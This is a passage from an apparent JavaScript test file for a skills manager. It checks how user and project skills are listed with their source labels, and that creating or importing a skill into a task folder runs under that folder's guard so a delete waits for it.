    expect(got.skills.map((r) => [r.name, r.source, r.sourceLabel, r.path])).toEqual([
      ["mine", "user", "All my projects", userSkill("mine")],
      ["shared", "project", "Shared with the project", projectSkill("shared")],
      ["old", "user", "All my projects", null],
    ]);
  });
});

describe("a copy into a task's folder", () => {
  for (const on of MODES) {
    test(`runs inside the task folder's guard, so a delete waits for it (disclaimed: ${on})`, async () => {
      disclaim(on);
      fillSource();
      const s = skills();
      await s.create(TASK, { name: "made", description: "x", body: "y", scope: "project" });
      const { previewId } = await s.previewImport(TASK, { path: source });
      await s.importPreviewed(TASK, { previewId, scope: "project" });
      expect(duringCalls).toEqual([{ folder: tree, skillThere: true }, { folder: tree, skillThere: true }]);
      // The account's folder is not a task's.
      await s.create(ACCOUNT, { name: "mine", description: "x", body: "y", scope: "user" });
      expect(duringCalls).toHaveLength(2);
    });
  }
});
